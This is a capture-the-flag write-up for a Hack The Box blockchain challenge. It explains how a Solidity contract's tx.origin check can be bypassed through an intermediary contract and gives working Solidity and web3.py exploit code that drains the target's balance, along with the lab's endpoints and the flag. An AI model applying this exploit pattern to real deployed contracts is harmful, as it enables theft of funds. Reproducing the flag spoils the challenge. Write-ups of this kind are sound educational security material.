# Distract and Destroy :  Runbook

HTB blockchain challenge | Very Easy | 130 XP | Flag: `HTB{tx.0r1gin_c4n_74k3_d0wn_4_m0n5732}`

## TL;DR
The `Creature` contract only takes damage when `attack()` is called while `_isOffBalance()` is true :  i.e. `tx.origin != msg.sender`. Damage also only applies when `msg.sender != aggro`. `aggro` is locked to the first caller.

Solution: set `aggro` to the user EOA with one direct `attack()` call, then deploy an attacker contract whose `go()` calls `target.attack(1000)`. The contract is `msg.sender` while `tx.origin` stays the EOA, so `_isOffBalance()` returns true and `msg.sender != aggro`, draining `lifePoints` to 0. Then call `loot()` to drain the contract balance and mark `isSolved()`.

## Prerequisites
- Parrot OS box with `python3`, `web3`, `eth-account`, `py-solc-x`, `solc 0.8.13`.
- HTB VPN connected to Machines network (target reachable).
- Challenge zip downloaded from HTB and unpacked (`hackthebox` password).

## Lab details
| Field | Value |
|---|---|
| Target host | `154.57.164.68:39947` |
| RPC endpoint | `http://154.57.164.68:39947/rpc` |
| Chain ID | `0x7a69` (31337) |
| Flag endpoint | `GET http://154.57.164.68:39947/flag` |
| Restart endpoint | `GET http://154.57.164.68:39947/restart` |
| Files | `Creature.sol`, `Setup.sol` |

## Step-by-step

### 1. Get connection info
```bash
curl -s http://154.57.164.68:39947/connection_info
```
Returns: `PrivateKey`, `Address` (user EOA), `TargetAddress` (Creature), `setupAddress` (Setup).

### 2. Analyze the vulnerability
`Creature.attack(_damage)`:
- Sets `aggro = msg.sender` if `aggro == address(0)` (first caller).
- Only reduces `lifePoints` when `_isOffBalance() && aggro != msg.sender`.
- `_isOffBalance()` returns `tx.origin != msg.sender`.

`Creature.loot()`: requires `lifePoints == 0`, then transfers the contract's full balance to `msg.sender`.

`Setup.isSolved()`: returns `true` when `address(TARGET).balance == 0`.

So we need:
1. `aggro` set to an address that is NOT our final attacker contract (use the user EOA).
2. Call `attack(1000)` from a contract so `msg.sender` = attacker contract, `tx.origin` = user EOA → `tx.origin != msg.sender` is true, and `msg.sender != aggro` is true → damage applies.
3. Repeat until `lifePoints == 0` (one hit of 1000 on 1000 life suffices).
4. Call `loot()` from the user EOA to drain the contract balance → `isSolved()` true.
5. GET `/flag`.

### 3. Compile the attacker contract
`Attacker.sol`:
```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

interface ICreature { function attack(uint256) external; }

contract Attacker {
    ICreature public target;
    constructor(address _target) { target = ICreature(_target); }
    function go() external { target.attack(1000); }
}
```

Compile:
```python
from solcx import compile_source, set_solc_version
set_solc_version('0.8.13')
src = open('Attacker.sol').read()
out = compile_source(src, output_values=['abi','bin'])
key = [k for k in out if 'Attacker' in k][0]
bin_code = out[key]['bin']
```
Append ABI-encoded constructor arg (`target` address) to `bin_code`, then deploy with web3.py.

### 4. Execute the exploit
```python
from web3 import Web3
from eth_account import Account

RPC = "http://154.57.164.68:39947/rpc"
w3 = Web3(Web3.HTTPProvider(RPC))
pk = "<PrivateKey from /connection_info>"
acct = Account.from_key(pk)
target = Web3.to_checksum_address("<TargetAddress>")

# Step A: lock aggro to the user EOA
tx = {'from': acct.address, 'to': target,
      'data': '0x' + Web3.keccak(text='attack(uint256)')[:4].hex() + '0'*64,
      'gas': 100000, 'gasPrice': w3.eth.gas_price,
      'nonce': w3.eth.get_transaction_count(acct.address),
      'chainId': w3.eth.chain_id}
signed = acct.sign_transaction(tx)
w3.eth.wait_for_transaction_receipt(w3.eth.send_raw_transaction(signed.raw_transaction))

# Step B: deploy Attacker contract targeting Creature
ctor = w3.eth.contract(abi=out[key]['abi'], bytecode=bin_code).constructor(target).build_transaction({'from': acct.address})['data']
tx = {'from': acct.address, 'data': ctor, 'gas': 500000, 'gasPrice': w3.eth.gas_price,
      'nonce': w3.eth.get_transaction_count(acct.address), 'chainId': w3.eth.chain_id}
signed = acct.sign_transaction(tx)
rcpt = w3.eth.wait_for_transaction_receipt(w3.eth.send_raw_transaction(signed.raw_transaction))
attacker = rcpt.contractAddress

# Step C: trigger attack from the contract (msg.sender = contract, tx.origin = EOA)
sel = Web3.keccak(text='go()')[:4].hex()
tx = {'from': acct.address, 'to': attacker, 'data': '0x' + sel,
      'gas': 200000, 'gasPrice': w3.eth.gas_price,
      'nonce': w3.eth.get_transaction_count(acct.address), 'chainId': w3.eth.chain_id}
signed = acct.sign_transaction(tx)
w3.eth.wait_for_transaction_receipt(w3.eth.send_raw_transaction(signed.raw_transaction))

# Step D: loot as the EOA
loot_sel = Web3.keccak(text='loot()')[:4].hex()
tx = {'from': acct.address, 'to': target, 'data': '0x' + loot_sel,
      'gas': 100000, 'gasPrice': w3.eth.gas_price,
      'nonce': w3.eth.get_transaction_count(acct.address), 'chainId': w3.eth.chain_id}
signed = acct.sign_transaction(tx)
w3.eth.wait_for_transaction_receipt(w3.eth.send_raw_transaction(signed.raw_transaction))
```

### 5. Retrieve the flag
```bash
curl -s http://154.57.164.68:39947/flag
# HTB{tx.0r1gin_c4n_74k3_d0wn_4_m0n5732}
```

### 6. Notes / pitfalls
- `POST /restart` returns 405; use `GET /restart`. Addresses change after every restart :  re-fetch `/connection_info`.
- If you call `attack()` directly from the EOA a second time, `msg.sender == aggro` → no damage. Always hit through the attacker contract after step A.
- One `attack(1000)` is enough because `lifePoints` starts at 1000.
- `/flag` returns 401 until `isSolved()` is true (target balance == 0).
- Solidity 0.8.13 required; install via `pip install --break-system-packages py-solc-x` then `solcx.install_solc('0.8.13')`.
